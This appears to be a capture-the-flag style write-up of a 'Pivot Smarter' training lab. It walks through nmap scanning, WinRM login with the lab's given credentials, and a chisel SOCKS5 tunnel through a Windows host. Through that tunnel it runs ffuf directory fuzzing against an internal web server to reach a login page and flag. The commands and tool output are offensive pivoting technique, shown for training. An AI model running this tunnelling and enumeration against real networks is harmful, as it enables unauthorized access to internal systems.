---
description: Pivoting Lab
cover: ../.gitbook/assets/pivot_smarter-cover.png
coverY: 32.536312849162016
coverHeight: 379
layout:
  width: default
  cover:
    visible: true
    size: hero
    mask: radial
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
tags:
  - chisel
  - ffuf
---

# Pivot Smarter

{% embed url="https://www.hacksmarter.org/courses/f55c9746-5ea7-4da6-bfcf-6ac6e21b2921/" %}

## Objective

You're a penetration tester on the Hack Smarter Red Team. During the engagement, you have discovered credentials for a web server but your attack machine does NOT have direct access to port 80 on the web server.

### Your goal:

1. Connect to the Windows Server.
2. Use the Windows Server as a pivot point to access the web server.
3. Discover the login for the web server.
4. Log in to demonstrate impact (and retrieve the flag).

#### **Windows Server - Credentials**

```
j.smith
HackSmarter123
```

#### **Web Server - Credentials**

```
t.ramsbey
HackSmarter123321123
```

## Enumeration

### Nmap

```
nmap 10.1.77.185 -T5
```

```
└─# nmap 10.1.77.185 -T5
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-11 09:36 +0530
Warning: 10.1.77.185 giving up on port because retransmission cap hit (2).
Nmap scan report for 10.1.77.185
Host is up (0.35s latency).
Not shown: 985 closed tcp ports (reset)
PORT      STATE    SERVICE
135/tcp   open     msrpc
139/tcp   open     netbios-ssn
212/tcp   filtered anet
301/tcp   filtered unknown
445/tcp   open     microsoft-ds
563/tcp   filtered snews
625/tcp   filtered apple-xsrvr-admin
1041/tcp  filtered danf-ak2
1971/tcp  filtered netop-school
3389/tcp  open     ms-wbt-server
5357/tcp  open     wsdapi
5985/tcp  open     wsman
6389/tcp  filtered clariion-evr01
9943/tcp  filtered unknown
28201/tcp filtered unknown
```

## Shell as j.smith

```
nxs 10.1.77.185 -u j.smith -p HackSmarter123
```

```
└─# nxs 10.1.77.185 -u j.smith -p HackSmarter123

nxs v0.4.7 10.1.77.185 · probe: 4/10 ports open · WMI, SMB, RDP, WINRM

10.1.77.185 · j.smith:HackSmarter123 · 4 protocols

  [*] WMI    AUTH     identity command returned no verifiable output
  [*] SMB    AUTH     shares parsed; no readable/writable disk shares
      ↳ name=EC2AMAZ-IIE0STR · domain=EC2AMAZ-IIE0STR · signing=True · SMBv1=None
  [*] RDP    AUTH     auth ok
  [+] WINRM  EXEC     whoami: ec2amaz-iie0str\j.smith
      ↳ PS> whoami
      ↳ ec2amaz-iie0str\j.smith
  Scanning protocols ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:36 · 0:00:00
```

{% embed url="https://github.com/nicetrykiddo/nxs" %}

```
evil-winrm -i 10.1.77.185 -u j.smith -p HackSmarter123
```

```
└─# evil-winrm -i 10.1.77.185 -u j.smith -p HackSmarter123

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\j.smith\Documents
```

## Pivoting

* I have uploaded chisel to `windows server`

```
*Evil-WinRM* PS C:\Users\j.smith\Documents> dir

    Directory: C:\Users\j.smith\Documents

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         12/8/2026   3:03 PM       11954176 chisel.exe
```

### Prerequisites on attacking machine

* `chisel` works on port `1080` so we add the following to `/etc/prochains.conf`

```
socks5 127.0.0.1 1080
```

```
└─$ tail -n 1 /etc/proxychains.conf
socks5 127.0.0.1 1080
```

* Now i ran `chisel server` on the `pivoting host`

```
./chisel server -p 1111 --socks5
```

```
*Evil-WinRM* PS C:\Users\j.smith\Documents> ./chisel server -p 1111 --socks5
chisel.exe : 2026/12/11 04:17:17 server: Fingerprint WM1lyd5rjzfX12bHzlk3YaCWQeBJMQZJMZRVFwqw+J8=
    + CategoryInfo          : NotSpecified: (2026/12/11 04:1...QZJMZRVFwqw+J8=:String) [], RemoteException
    + FullyQualifiedErrorId : NativeCommandError
2026/12/11 04:17:17 server: Listening on http://0.0.0.0:11112026/12/11 04:17:24 server: session#1: Client version (1.13.0-0kali1) differs from server version (1.12.0)2026/12/11 04:17:24 server: session#1: Open (user=- addr=10.0.0.247:33226 remotes=127.0.0.1:1080:socks)
```

* I also ran `chisel client` on the `attacking system`

```
chisel client 10.1.77.185:1111 socks
```

```
└─$ chisel client 10.1.77.185:1111 socks
2026/12/11 09:47:20 client: Connecting to ws://10.1.77.185:1111
2026/12/11 09:47:20 client: tun: proxy#127.0.0.1:1080=>socks: Listening
2026/12/11 09:47:24 client: Connected (Latency 407.973528ms)
```

## Web Server

* I enumerated the `webserver` using `ffuf`

```
└─$ ffuf -u http://10.1.249.193/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt -e .html -x socks5://127.0.0.1:1080

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.3.0
________________________________________________

 :: Method           : GET
 :: URL              : http://10.1.249.193/FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt
 :: Extensions       : .html
 :: Follow redirects : false
 :: Calibration      : false
 :: Proxy            : socks5://127.0.0.1:1080
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

.html                   [Status: 403, Size: 277, Words: 20, Lines: 10, Duration: 405ms]
login.html              [Status: 200, Size: 423, Words: 49, Lines: 6, Duration: 318ms]
[WARN] Caught keyboard interrupt (Ctrl-C)
```

* We find `/login.html`
* I configured `firefox` to use `chisel socks5 proxy`

![Configuring Proxy](<../.gitbook/assets/image (12).png>)

![Login portal](<../.gitbook/assets/image 1 (11).png>)

* We `login` with the given `creds`

![Flag](<../.gitbook/assets/Pasted image.png>)

<figure><img src="../.gitbook/assets/image (14).png" alt=""><figcaption></figcaption></figure>
